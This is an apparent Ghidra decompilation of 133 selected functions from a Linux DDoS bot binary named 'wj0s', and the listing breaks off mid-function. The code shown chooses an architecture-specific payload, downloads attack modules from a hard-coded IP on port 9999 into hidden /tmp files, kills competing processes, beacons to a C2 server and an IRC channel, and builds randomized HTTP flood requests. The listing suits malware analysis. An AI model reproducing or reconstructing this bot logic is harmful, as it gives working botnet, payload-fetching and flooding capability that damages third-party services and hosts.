/*
 * Decompilato con Ghidra 11.4.3
 * Programma: wj0s_x86_64
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 133 di 1786 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- thunk_FUN_004c2f00 @ 00401070 ----

void thunk_FUN_004c2f00(void)

{
  (*(code *)PTR_FUN_0054f028)();
  return;
}

// ---- thunk_FUN_004c2f80 @ 00401140 ----

void thunk_FUN_004c2f80(void)

{
  (*(code *)PTR_FUN_0054f090)();
  return;
}

// ---- entry @ 00402880 ----

void processEntry entry(undefined8 param_1,undefined8 param_2)

{
  undefined1 auStack_8 [8];
  
  FUN_0041fc20(&LAB_00401c29,param_2,&stack0x00000008,0,0,param_1,auStack_8);
  do {
  } while( true );
}

// ---- FUN_00402c06 @ 00402c06 ----

void FUN_00402c06(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  
  iVar1 = FUN_00459f30("/dev/urandom",0);
  if (-1 < iVar1) {
    FUN_00459ff0(iVar1,param_1,param_2);
    FUN_00459d80(iVar1);
    return;
  }
  return;
}

// ---- FUN_00403d77 @ 00403d77 ----

void FUN_00403d77(undefined2 param_1)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  long lVar6;
  undefined4 *puVar7;
  long in_FS_OFFSET;
  byte bVar8;
  undefined1 auVar9 [16];
  int local_3f4;
  undefined1 local_3f0 [16];
  undefined4 local_3e0 [16];
  undefined1 local_3a0 [64];
  undefined1 local_360 [64];
  undefined1 local_320 [96];
  undefined1 local_2c0 [128];
  undefined1 local_240 [512];
  long local_40;
  
  bVar8 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  lVar3 = FUN_0042bf70("/proc/net/udp","r");
  if (lVar3 != 0) {
    FUN_0045c180(local_3f0,0x10,2,0x10,&DAT_004fa11d,param_1);
    lVar4 = FUN_0042bc30(local_240,0x200,lVar3);
    if (lVar4 != 0) {
      while( true ) {
        lVar4 = FUN_0042bc30(local_240,0x200,lVar3);
        if (lVar4 == 0) break;
        puVar7 = local_3e0;
        for (lVar4 = 0x10; lVar4 != 0; lVar4 = lVar4 + -1) {
          *puVar7 = 0;
          puVar7 = puVar7 + (ulong)bVar8 * -2 + 1;
        }
        local_3f4 = 0;
        iVar1 = FUN_00421f80(local_240," %*d: %63s %*s %*s %*s %*s %*s %*u %*u %u",local_3e0,
                             &local_3f4);
        if (iVar1 == 2) {
          lVar4 = thunk_FUN_0043f7e0(local_3e0,local_3f0);
          if ((lVar4 != 0) && (local_3f4 != 0)) {
            FUN_0045c180(local_3a0,0x40,2,0x40,"socket:[%u]");
            lVar4 = FUN_00456a30("/proc");
            if (lVar4 != 0) {
              while( true ) {
                lVar5 = FUN_00456c30(lVar4);
                if (lVar5 == 0) break;
                if ((byte)(*(char *)(lVar5 + 0x13) - 0x30U) < 10) {
                  iVar1 = FUN_004205e0(lVar5 + 0x13);
                  if (1 < iVar1) {
                    iVar2 = FUN_00457fa0();
                    if (iVar2 != iVar1) {
                      FUN_0045c180(local_360,0x40,2,0x40,"/proc/%d/fd",iVar1);
                      lVar5 = FUN_00456a30(local_360);
                      if (lVar5 != 0) {
                        do {
                          do {
                            do {
                              auVar9 = FUN_00456c30(lVar5);
                              lVar6 = auVar9._0_8_;
                              if (lVar6 == 0) goto LAB_00403fc0;
                            } while (*(char *)(lVar6 + 0x13) == '.');
                            lVar6 = lVar6 + 0x13;
                            FUN_0045c180(local_320,0x60,2,0x60,"%s/%s",local_360,lVar6,auVar9._8_8_)
                            ;
                            auVar9 = FUN_0045a010(local_320,local_2c0,0x7f);
                          } while (auVar9._0_8_ < 1);
                          local_2c0[auVar9._0_8_] = 0;
                          iVar2 = thunk_FUN_0043eb60(local_2c0,local_3a0,auVar9._8_8_,lVar6);
                        } while (iVar2 != 0);
                        FUN_004204e0(iVar1,9);
LAB_00403fc0:
                        FUN_004568d0(lVar5);
                      }
                    }
                  }
                }
              }
              FUN_004568d0(lVar4);
            }
          }
        }
      }
    }
    FUN_0042b970(lVar3);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_004044b8 @ 004044b8 ----

char * FUN_004044b8(long param_1)

{
  undefined4 uVar1;
  int iVar2;
  char *pcVar3;
  
  pcVar3 = "wj0s.x86_64";
  if (param_1 != 0) {
    uVar1 = FUN_00404111();
    iVar2 = FUN_004043e7(param_1,uVar1,&DAT_004fa1d5);
    if (iVar2 == -1) {
      iVar2 = FUN_004043e7(param_1,uVar1,"amd64");
      if (iVar2 == -1) {
        iVar2 = FUN_004043e7(param_1,uVar1,&DAT_004fa199);
        pcVar3 = "wj0s.i686";
        if (iVar2 == -1) {
          iVar2 = FUN_004043e7(param_1,uVar1,&DAT_004fa1e2);
          if (iVar2 == -1) {
            iVar2 = FUN_004043e7(param_1,uVar1,&DAT_004fa1e7);
            if (iVar2 == -1) {
              iVar2 = FUN_004043e7(param_1,uVar1,"aarch64");
              pcVar3 = "wj0s.arm64";
              if (iVar2 == -1) {
                iVar2 = FUN_004043e7(param_1,uVar1,"arm64");
                if (iVar2 == -1) {
                  iVar2 = FUN_004043e7(param_1,uVar1,"armv7");
                  pcVar3 = "wj0s.arm7";
                  if (iVar2 == -1) {
                    iVar2 = FUN_004043e7(param_1,uVar1,&DAT_004fa1b6);
                    pcVar3 = "wj0s.arm";
                    if (iVar2 == -1) {
                      iVar2 = FUN_004043e7(param_1,uVar1,"mipsel");
                      pcVar3 = "wj0s.mipsel";
                      if (iVar2 == -1) {
                        iVar2 = FUN_004043e7(param_1,uVar1,&DAT_004fa1cb);
                        pcVar3 = "wj0s.mips";
                        if (iVar2 == -1) {
                          iVar2 = FUN_004043e7(param_1,uVar1,&DAT_004fa1a3);
                          pcVar3 = "wj0s.ppc";
                          if (iVar2 == -1) {
                            iVar2 = FUN_004043e7(param_1,uVar1,"powerpc");
                            if (iVar2 == -1) {
                              iVar2 = FUN_004043e7(param_1,uVar1,&DAT_004fa190);
                              pcVar3 = "wj0s.sh4";
                              if (iVar2 == -1) {
                                pcVar3 = "wj0s.x86_64";
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  return pcVar3;
}

// ---- FUN_004049f8 @ 004049f8 ----

int FUN_004049f8(undefined8 param_1,undefined4 param_2,undefined8 param_3,undefined8 param_4)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined1 *puVar6;
  int iVar7;
  long in_FS_OFFSET;
  undefined2 local_1250;
  undefined2 local_124e;
  int local_124c;
  undefined1 local_1240 [512];
  undefined1 local_1040 [4096];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar2 = FUN_0045bf00(2,1,0);
  if (-1 < iVar2) {
    FUN_004042ad(&local_1250,0x10);
    local_1250 = 2;
    local_124e = CONCAT11((char)param_2,(char)((uint)param_2 >> 8));
    iVar3 = FUN_0045c550(param_1);
    if (((iVar3 != -1) || (iVar3 = FUN_0040469f(param_1), iVar3 != 0)) &&
       (local_124c = iVar3, iVar3 = FUN_0045bd70(iVar2,&local_1250,0x10), -1 < iVar3)) {
      iVar7 = 0;
      bVar1 = false;
      iVar3 = FUN_0045c180(local_1240,0x200,2,0x200,
                           "GET /%s HTTP/1.1\r\nHost: %s:%d\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n"
                           ,param_3,param_1);
      FUN_0045be70(iVar2,local_1240,(long)iVar3,0);
      iVar3 = FUN_00459f30(param_4,0x241,0x1ed);
      if (-1 < iVar3) {
LAB_00404b14:
        puVar6 = local_1040;
        iVar4 = FUN_0045be40(iVar2,puVar6,0x1000,0);
        if (0 < iVar4) {
          if (!bVar1) goto code_r0x00404b3b;
          goto LAB_00404b74;
        }
        FUN_00459d80(iVar3,iVar4);
        FUN_00459d80(iVar2);
        if ((0 < iVar7) && (bVar1)) goto LAB_00404ba2;
        goto LAB_00404a90;
      }
    }
    FUN_00459d80(iVar2);
  }
LAB_00404a90:
  iVar7 = -1;
LAB_00404ba2:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar7;
  }
  FUN_0045c240();
code_r0x00404b3b:
  iVar5 = FUN_004043ac(puVar6,iVar4,"\r\n\r\n");
  if (iVar5 != -1) {
    bVar1 = true;
    iVar4 = iVar4 - (iVar5 + 4);
    if (0 < iVar4) {
      puVar6 = puVar6 + (iVar5 + 4);
LAB_00404b74:
      iVar7 = iVar7 + iVar4;
      FUN_0045a1c0(iVar3,puVar6,(long)iVar4);
    }
  }
  goto LAB_00404b14;
}

// ---- FUN_00405319 @ 00405319 ----

undefined8 FUN_00405319(char *param_1,char *param_2)

{
  int iVar1;
  undefined8 uVar2;
  undefined8 extraout_RDX;
  long *plVar3;
  long *plVar4;
  long in_FS_OFFSET;
  char *pcVar5;
  long local_3a8 [4];
  undefined1 *local_388;
  undefined *local_380;
  undefined *local_378;
  char *local_370;
  char *local_368;
  char *local_360;
  char *local_358;
  char *local_350;
  undefined8 local_348;
  char local_340 [256];
  undefined1 local_240 [512];
  long local_40;
  
  plVar4 = local_3a8;
  plVar3 = local_3a8;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if ((param_1 != (char *)0x0) && (param_2 != (char *)0x0)) {
    iVar1 = FUN_004049f8("217.216.234.216",9999,param_1,param_2);
    if ((0 < iVar1) && (iVar1 = FUN_0040528d(param_2), iVar1 != 0)) {
LAB_0040547b:
      uVar2 = 1;
      goto LAB_004055d8;
    }
    local_3a8[3] = 0;
    local_3a8[0] = DAT_0055d680;
    local_3a8[1] = DAT_0055d678;
    local_3a8[2] = DAT_0055d670;
    while( true ) {
      if (*plVar4 == 0) break;
      iVar1 = FUN_0040420e(*plVar4,local_240);
      if (iVar1 == 0) {
        FUN_0045c180(local_340,0x100,2,0x100,"http://%s:%d/%s","217.216.234.216",9999,param_1);
        local_380 = &DAT_004fa2ff;
        local_378 = &DAT_004fa302;
        local_370 = "10";
        local_368 = "-O";
        local_350 = (char *)0x0;
        local_388 = local_240;
        local_360 = param_2;
        local_358 = local_340;
        iVar1 = FUN_0040400c(&local_388);
        if ((iVar1 == 0) && (iVar1 = FUN_0040528d(param_2), iVar1 != 0)) goto LAB_0040547b;
      }
      plVar4 = plVar4 + 1;
    }
    local_3a8[3] = 0;
    local_3a8[0] = DAT_0055d668;
    local_3a8[1] = DAT_0055d660;
    local_3a8[2] = DAT_0055d658;
    for (; *plVar3 != 0; plVar3 = plVar3 + 1) {
      iVar1 = FUN_0040420e(*plVar3,local_240);
      if (iVar1 == 0) {
        uVar2 = 9999;
        pcVar5 = param_1;
        FUN_0045c180(local_340,0x100,2,0x100,"http://%s:%d/%s","217.216.234.216");
        local_380 = &DAT_004fa308;
        local_378 = &DAT_004fa30b;
        local_360 = (char *)0x0;
        local_388 = local_240;
        local_370 = param_2;
        local_368 = local_340;
        iVar1 = FUN_0040400c(&local_388);
        if ((iVar1 == 0) && (iVar1 = FUN_0040528d(param_2,pcVar5,extraout_RDX,uVar2), iVar1 != 0))
        goto LAB_0040547b;
      }
    }
    iVar1 = FUN_0040420e(DAT_0055d600,local_240);
    if (iVar1 == 0) {
      local_380 = &DAT_004fa30e;
      local_378 = &DAT_00516722;
      local_370 = "-p";
      local_368 = "fuckoff";
      local_360 = "217.216.234.216";
      local_348 = 0;
      local_388 = local_240;
      local_358 = param_1;
      local_350 = param_2;
      iVar1 = FUN_0040400c(&local_388);
      if ((iVar1 == 0) && (iVar1 = FUN_0040528d(param_2), iVar1 != 0)) goto LAB_0040547b;
    }
  }
  uVar2 = 0xffffffff;
LAB_004055d8:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_0045c240();
}

// ---- FUN_00405602 @ 00405602 ----

undefined8 FUN_00405602(long param_1,long param_2,undefined2 param_3,undefined4 param_4)

{
  int iVar1;
  long lVar2;
  char *pcVar3;
  undefined4 *puVar4;
  long in_FS_OFFSET;
  undefined1 *local_1a8;
  char *local_1a0;
  long local_198;
  undefined1 *local_190;
  undefined1 *local_188;
  undefined *local_180;
  undefined *local_178;
  undefined *local_170;
  undefined8 local_168;
  undefined1 local_160 [16];
  undefined1 local_150 [16];
  undefined4 local_140 [16];
  undefined1 local_100 [64];
  undefined1 local_c0 [128];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if ((param_1 != 0) && (param_2 != 0)) {
    puVar4 = local_140;
    for (lVar2 = 0x10; lVar2 != 0; lVar2 = lVar2 + -1) {
      *puVar4 = 0;
      puVar4 = puVar4 + 1;
    }
    FUN_00404679(local_140,0x40);
    iVar1 = thunk_FUN_0043eb60(local_140,&DAT_004fa1d5);
    if (iVar1 == 0) {
      pcVar3 = "amd64";
    }
    else {
      iVar1 = thunk_FUN_0043eb60(local_140,&DAT_004fa199);
      if (iVar1 == 0) {
        pcVar3 = "386";
      }
      else {
        iVar1 = thunk_FUN_0043eb60(local_140,"aarch64");
        if (iVar1 == 0) {
          pcVar3 = "arm64";
        }
        else {
          iVar1 = thunk_FUN_0043eb60(local_140,"armv7");
          if (iVar1 == 0) {
            pcVar3 = "arm7";
          }
          else {
            iVar1 = thunk_FUN_0043eb60(local_140,&DAT_004fa1b6);
            if (iVar1 == 0) {
              pcVar3 = "arm";
            }
            else {
              iVar1 = thunk_FUN_0043eb60(local_140,"mipsel");
              if (iVar1 == 0) {
                pcVar3 = "mipsel";
              }
              else {
                iVar1 = thunk_FUN_0043eb60(local_140,&DAT_004fa1cb);
                pcVar3 = "mips";
                if (iVar1 != 0) goto LAB_004058ce;
              }
            }
          }
        }
      }
    }
    FUN_0045c180(local_100,0x40,2,0x40,"methods.%s",pcVar3);
    FUN_0045c180(local_c0,0x80,2,0x80,"/tmp/.m_%s",pcVar3);
    iVar1 = FUN_00459cf0(local_c0,1);
    if (iVar1 != 0) {
      iVar1 = FUN_00405319(local_100,local_c0);
      if (iVar1 != 1) goto LAB_004058ce;
      FUN_00459d50(local_c0,0x1ed);
    }
    iVar1 = FUN_0040528d(local_c0);
    if (iVar1 != 0) {
      FUN_0045c180(local_160,0x10,2,0x10,"%u",param_3);
      FUN_0045c180(local_150,0x10,2,0x10,"%u",param_4);
      iVar1 = thunk_FUN_0043eb60(param_1,&DAT_004fa0af);
      if (iVar1 == 0) {
        local_1a0 = "cf";
        local_180 = &DAT_004fb769;
        local_178 = &DAT_004fa1d9;
        local_170 = &DAT_00517f06;
        local_168 = 0;
      }
      else {
        iVar1 = thunk_FUN_0043eb60(param_1,"discord");
        if (iVar1 != 0) goto LAB_004058ce;
        local_1a0 = "discord";
        local_180 = (undefined *)0x0;
      }
      local_1a8 = local_c0;
      local_198 = param_2;
      local_190 = local_160;
      local_188 = local_150;
      FUN_00457180(local_c0,&local_1a8);
    }
  }
LAB_004058ce:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0xffffffff;
  }
  FUN_0045c240();
}

// ---- FUN_004058fd @ 004058fd ----

int FUN_004058fd(uint param_1)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  long in_FS_OFFSET;
  undefined2 local_40;
  undefined2 local_3e;
  undefined8 local_3c;
  undefined4 local_34;
  long local_30;
  
  iVar4 = 4;
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  local_34 = 0;
  local_3c = 0;
  local_3e = CONCAT11((char)param_1,(char)(param_1 >> 8));
  local_40 = 2;
  uVar1 = FUN_0045c550("127.0.0.1");
  local_3c = CONCAT44(local_3c._4_4_,uVar1);
  do {
    iVar2 = FUN_0045bf00(2,2,0);
    if (iVar2 < 0) {
      iVar2 = 0;
      goto LAB_004059a3;
    }
    iVar3 = FUN_0045bd40(iVar2,&local_40,0x10);
    if (iVar3 == 0) goto LAB_004059a3;
    FUN_00459d80(iVar2);
    FUN_00403d77(param_1 & 0xffff);
    FUN_0045b1c0(150000);
    iVar4 = iVar4 + -1;
  } while (iVar4 != 0);
  iVar2 = -1;
LAB_004059a3:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar2;
}

// ---- FUN_00405f72 @ 00405f72 ----

void FUN_00405f72(long param_1,ushort param_2,uint param_3,undefined4 param_4)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined8 uVar6;
  long lVar7;
  undefined4 *puVar8;
  undefined8 *puVar9;
  undefined8 *puVar10;
  long in_FS_OFFSET;
  bool bVar11;
  byte bVar12;
  undefined1 local_d18 [56];
  undefined1 local_ce0 [256];
  undefined1 local_be0 [512];
  undefined1 local_9e0 [64];
  uint local_9a0;
  undefined4 local_99c;
  int local_998;
  undefined4 local_994;
  uint local_990;
  long local_988;
  undefined8 local_980 [192];
  undefined1 local_380 [64];
  undefined4 local_340 [64];
  undefined4 local_240 [128];
  long local_40;
  
  bVar12 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_00420140(0xd,1);
  puVar8 = local_340;
  for (lVar7 = 0x40; lVar7 != 0; lVar7 = lVar7 + -1) {
    *puVar8 = 0;
    puVar8 = puVar8 + (ulong)bVar12 * -2 + 1;
  }
  puVar8 = local_240;
  for (lVar7 = 0x80; lVar7 != 0; lVar7 = lVar7 + -1) {
    *puVar8 = 0;
    puVar8 = puVar8 + (ulong)bVar12 * -2 + 1;
  }
  iVar2 = thunk_FUN_0043ecd0(param_1,"http://",7);
  if (iVar2 == 0) {
    param_1 = param_1 + 7;
    bVar11 = true;
    bVar1 = false;
  }
  else {
    iVar2 = thunk_FUN_0043ecd0(param_1,"https://",8);
    bVar11 = iVar2 == 0;
    if (bVar11) {
      param_1 = param_1 + 8;
    }
    bVar1 = true;
  }
  puVar4 = (undefined *)thunk_FUN_0043ea70(param_1,0x2f);
  puVar5 = (undefined *)thunk_FUN_0043ea70(param_1,0x3a);
  if (puVar5 == (undefined *)0x0) {
    if (puVar4 != (undefined *)0x0) goto LAB_004060df;
    FUN_004041e1(local_340,param_1);
    if (param_2 == 0) {
      uVar3 = (-(uint)!(bool)(bVar1 & bVar11) & 0xfffffe95) + 0x1bb;
    }
    else {
      uVar3 = (uint)param_2;
    }
  }
  else {
    if ((puVar4 != (undefined *)0x0) && (puVar4 <= puVar5)) {
LAB_004060df:
      iVar2 = (int)puVar4 - (int)param_1;
      if (0xff < iVar2) {
        iVar2 = 0xff;
      }
      FUN_0045c2a0(local_340,param_1,(long)iVar2,0x100);
      *(undefined1 *)((long)local_340 + (long)iVar2) = 0;
      uVar3 = (uint)param_2;
      if (param_2 == 0) {
        uVar3 = (-(uint)!bVar1 & 0xfffffe95) + 0x1bb;
      }
      goto LAB_0040616c;
    }
    iVar2 = (int)puVar5 - (int)param_1;
    if (0xff < iVar2) {
      iVar2 = 0xff;
    }
    FUN_0045c2a0(local_340,param_1,(long)iVar2,0x100);
    *(undefined1 *)((long)local_340 + (long)iVar2) = 0;
    uVar3 = FUN_004205e0(puVar5 + 1);
    if (((int)uVar3 < 1) && (uVar3 = (uint)param_2, param_2 == 0)) {
      uVar3 = (-(uint)!bVar1 & 0xfffffe95) + 0x1bb;
    }
    if (puVar4 != (undefined *)0x0) goto LAB_0040616c;
  }
  puVar4 = &DAT_00517e59;
LAB_0040616c:
  FUN_004041e1(local_240,puVar4);
  iVar2 = FUN_0040469f(local_340);
  if (iVar2 != 0) {
    uVar6 = FUN_0045c320(iVar2);
    FUN_004041e1(local_380,uVar6);
    FUN_004041e1(local_ce0,local_340);
    FUN_004041e1(local_be0,local_240);
    FUN_004041e1(local_9e0,local_380);
    local_9a0 = uVar3;
    local_99c = param_4;
    local_994 = FUN_00404111(local_240);
    lVar7 = thunk_FUN_0043ea70(local_240,0x3f);
    local_990 = (uint)(lVar7 != 0);
    local_988 = FUN_00456800(0);
    local_988 = (ulong)param_3 + local_988;
    lVar7 = FUN_00459670(0x54);
    if (0x40 < lVar7) {
      lVar7 = 0x40;
    }
    if (lVar7 < 1) {
      lVar7 = 1;
    }
    iVar2 = (int)lVar7 * 4;
    if (0xc0 < iVar2) {
      iVar2 = 0xc0;
    }
    if (iVar2 < 0x10) {
      iVar2 = 0x10;
    }
    local_998 = (int)lVar7 * 0x18 + 0xc0;
    if (0x400 < local_998) {
      local_998 = 0x400;
    }
    FUN_00433d20(local_d18);
    FUN_00433d60(local_d18,0x30000);
    puVar9 = local_980;
    do {
      puVar10 = puVar9 + 1;
      FUN_004345d0(puVar9,local_d18,&LAB_00408092,local_ce0);
      puVar9 = puVar10;
    } while (puVar10 != local_980 + iVar2);
    lVar7 = 0;
    FUN_00433ce0(local_d18);
    do {
      puVar9 = local_980 + lVar7;
      lVar7 = lVar7 + 1;
      FUN_00435750(*puVar9,0);
    } while ((int)lVar7 < iVar2);
  }
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_0045c240();
}

// ---- FUN_00406972 @ 00406972 ----

ulong FUN_00406972(void)

{
  int iVar1;
  ulong uVar2;
  long in_FS_OFFSET;
  undefined4 local_44;
  undefined2 local_40;
  undefined2 local_3e;
  undefined4 uStack_3c;
  undefined2 uStack_38;
  undefined6 uStack_36;
  undefined1 local_30 [4];
  uint local_2c;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_0045bf00(2,2,0);
  if (iVar1 < 0) {
    if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
      uVar2 = FUN_0045c550("127.0.0.1");
      return uVar2;
    }
  }
  else {
    local_40 = 2;
    local_3e = 0;
    uStack_3c = 0;
    uStack_38 = 0;
    uStack_36 = 0;
    uStack_3c = FUN_0045c550("8.8.8.8");
    local_3e = 0x3500;
    FUN_0045bd70(iVar1,&local_40,0x10);
    local_44 = 0x10;
    FUN_0045bda0(iVar1,local_30,&local_44);
    FUN_00459d80(iVar1);
    if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
      return (ulong)local_2c;
    }
  }
  FUN_0045c240();
}

// ---- FUN_004072d1 @ 004072d1 ----

void FUN_004072d1(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  int iVar2;
  long in_FS_OFFSET;
  undefined1 auVar3 [16];
  undefined1 local_420 [1024];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_0040719a(param_1,0x1bb);
  if (iVar1 != -1) {
    auVar3 = FUN_00456800(0);
    iVar2 = FUN_0045c180(local_420,0x400,2,0x400,
                         "POST /api/v1/beacon HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nX-Bot-Id: %s\r\nX-Campaign: %s\r\nX-Arch: %s\r\nContent-Type: application/json\r\nContent-Length: 118\r\nConnection: close\r\n\r\n{\"id\":\"%s\",\"cmp\":\"%s\",\"stage\":\"beacon\",\"uptime\":%u,\"token\":\"eyJhbGciOiJIUzI1NiJ9.decoy.token\"}"
                         ,param_2,
                         "Mozilla/5.0 (Windows NT 6.1; WOW64) Chrome/54.0.2840.87 Safari/537.36",
                         &DAT_005193c0,"op-cascade-2024",&DAT_004fa1d5,&DAT_005193c0,
                         "op-cascade-2024",auVar3);
    if (0 < iVar2) {
      FUN_0045be70(iVar1,local_420,(long)iVar2,0x4000);
    }
    FUN_00459d80(iVar1);
  }
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_00407399 @ 00407399 ----

void FUN_00407399(void)

{
  int iVar1;
  long in_FS_OFFSET;
  undefined1 local_220 [512];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_0040719a("185.199.108.153",0x1a0b);
  if (iVar1 != -1) {
    FUN_0045c180(local_220,0x200,2,0x200,
                 "NICK bot-%s\r\nUSER %s 8 * :%s\r\nJOIN #%s\r\nPRIVMSG #%s :HTTPFLOOD ready\r\n",
                 "2a91c4d5e6f7","2a91c4d5e6f7",&DAT_005193c0,"op-cascade-2024","op-cascade-2024");
    FUN_0045be70(iVar1,local_220,0x96,0x4000);
    FUN_00459d80(iVar1);
  }
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_004075b2 @ 004075b2 ----

undefined4 FUN_004075b2(undefined8 param_1)

{
  undefined *puVar1;
  bool bVar2;
  bool bVar3;
  uint uVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  ulong uVar10;
  undefined8 uVar11;
  undefined *puVar12;
  char *pcVar13;
  undefined1 *puVar14;
  char *pcVar15;
  long in_FS_OFFSET;
  long local_1c0;
  char *local_1b0;
  undefined4 local_1a4;
  undefined1 local_1a0 [160];
  undefined1 local_100 [192];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar10 = FUN_004059c5();
  uVar8 = (uint)((uVar10 & 0xffffffff) % 100);
  if (uVar8 < 0x32) {
    bVar2 = false;
    pcVar15 = "GET";
  }
  else if (uVar8 < 0x46) {
    bVar2 = true;
    pcVar15 = "POST";
  }
  else if (uVar8 < 0x50) {
    bVar2 = false;
    pcVar15 = "HEAD";
  }
  else if (uVar8 < 0x56) {
    bVar2 = false;
    pcVar15 = "OPTIONS";
  }
  else if (uVar8 < 0x5c) {
    bVar2 = true;
    pcVar15 = "PUT";
  }
  else if (uVar8 < 0x60) {
    bVar2 = true;
    pcVar15 = "PATCH";
  }
  else {
    bVar2 = false;
    pcVar15 = "DELETE";
  }
  uVar10 = FUN_004059c5();
  local_1b0 = "HTTP/1.0";
  iVar9 = (int)((uVar10 & 0xffffffff) % 10);
  if (iVar9 != 0) {
    local_1b0 = "HTTP/1.1";
  }
  uVar10 = FUN_004059c5();
  puVar1 = (&PTR_s_google_com_005475e0)[(int)((uVar10 & 0xffffffff) % 0xc)];
  uVar10 = FUN_004059c5();
  uVar8 = (uint)((uVar10 & 0xffffffff) % 100);
  puVar14 = local_1a0;
  if (uVar8 < 0x2d) {
    uVar10 = FUN_004059c5();
    puVar12 = (&PTR_DAT_00547320)[(int)((uVar10 & 0xffffffff) % 0xe)];
LAB_004076fa:
    FUN_004220e0(local_1a0,0xa0,"%s",puVar12);
  }
  else {
    if (uVar8 < 0x46) {
      uVar8 = FUN_004059c5();
      puVar12 = (&PTR_s__wp_login_php_005472e0)[uVar8 & 7];
      goto LAB_004076fa;
    }
    uVar5 = FUN_004059c5();
    uVar8 = FUN_004059c5();
    uVar4 = FUN_004059c5();
    FUN_0045c180(local_1a0,0xa0,2,0xa0,"%s%cid=%u&ref=home",
                 (&PTR_s__api_v1_users_005472a0)[uVar4 & 7],
                 (-(uint)((uVar8 & 1) == 0) & 0xffffffe7) + 0x3f,uVar5);
  }
  if (bVar2) {
    uVar10 = FUN_004059c5();
    puVar14 = local_100;
    if ((uVar10 & 1) == 0) {
      uVar8 = FUN_004059c5();
      uVar5 = FUN_004059c5();
      uVar10 = FUN_004059c5();
      bVar3 = false;
      iVar7 = FUN_0045c180(puVar14,0xc0,2,0xc0,"email=u%u@m.example&pass=%08x&remember=%d",
                           (uVar10 & 0xffffffff) % 9999999,uVar5,uVar8 & 1);
    }
    else {
      uVar11 = FUN_00456800(0);
      uVar5 = FUN_004059c5();
      uVar6 = FUN_004059c5();
      iVar7 = FUN_0045c180(puVar14,0xc0,2,0xc0,"{\"user\":\"%u\",\"sid\":\"%08x\",\"ts\":%lu}",uVar6
                           ,uVar5,uVar11);
      bVar3 = bVar2;
    }
    local_1c0 = (long)iVar7;
  }
  else {
    bVar3 = false;
    local_1c0 = 0;
  }
  local_1a4 = 0;
  iVar7 = FUN_004074cf(param_1,0x800,&local_1a4,"%s %s %s\r\n",pcVar15,local_1a0,local_1b0);
  if ((iVar7 == 0) &&
     (iVar7 = FUN_004074cf(param_1,0x800,&local_1a4,"Host: %s\r\n",puVar1,puVar14), iVar7 == 0)) {
    uVar10 = FUN_004059c5();
    iVar7 = FUN_004074cf(param_1,0x800,&local_1a4,"User-Agent: %s\r\n",
                         (&PTR_s_Mozilla_5_0__Windows_NT_10_0__Wi_00547580)
                         [(int)((uVar10 & 0xffffffff) % 10)]);
    if (iVar7 == 0) {
      uVar10 = FUN_004059c5();
      pcVar15 = 
      "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\n"
      ;
      uVar8 = (uint)((uVar10 & 0xffffffff) % 100);
      if ((uVar8 < 0x2d) ||
         (pcVar15 = "Accept: application/json, text/plain, */*\r\n", uVar8 < 0x3c)) {
LAB_00407930:
        iVar7 = FUN_004074cf(param_1,0x800,&local_1a4,pcVar15);
      }
      else {
        if (0x4a < uVar8) {
          pcVar15 = 
          "Accept: image/avif,image/webp,image/png,image/svg+xml,image/*;q=0.8,*/*;q=0.5\r\n";
          goto LAB_00407930;
        }
        uVar10 = FUN_004059c5();
        pcVar15 = "*/*";
        if ((uVar10 & 1) != 0) {
          pcVar15 = "text/css,*/*;q=0.1";
        }
        iVar7 = FUN_004074cf(param_1,0x800,&local_1a4,"Accept: %s\r\n",pcVar15);
      }
      if (iVar7 == 0) {
        uVar8 = FUN_004059c5();
        iVar7 = FUN_004074cf(param_1,0x800,&local_1a4,"Accept-Language: %s\r\n",
                             (&PTR_s_en_US_en_q_0_9_00547540)[uVar8 & 7]);
        if (iVar7 == 0) {
          if (iVar9 == 0) {
            uVar10 = FUN_004059c5();
            pcVar15 = "gzip, deflate";
            iVar7 = (int)((uVar10 & 0xffffffff) % 3);
          }
          else {
            uVar10 = FUN_004059c5();
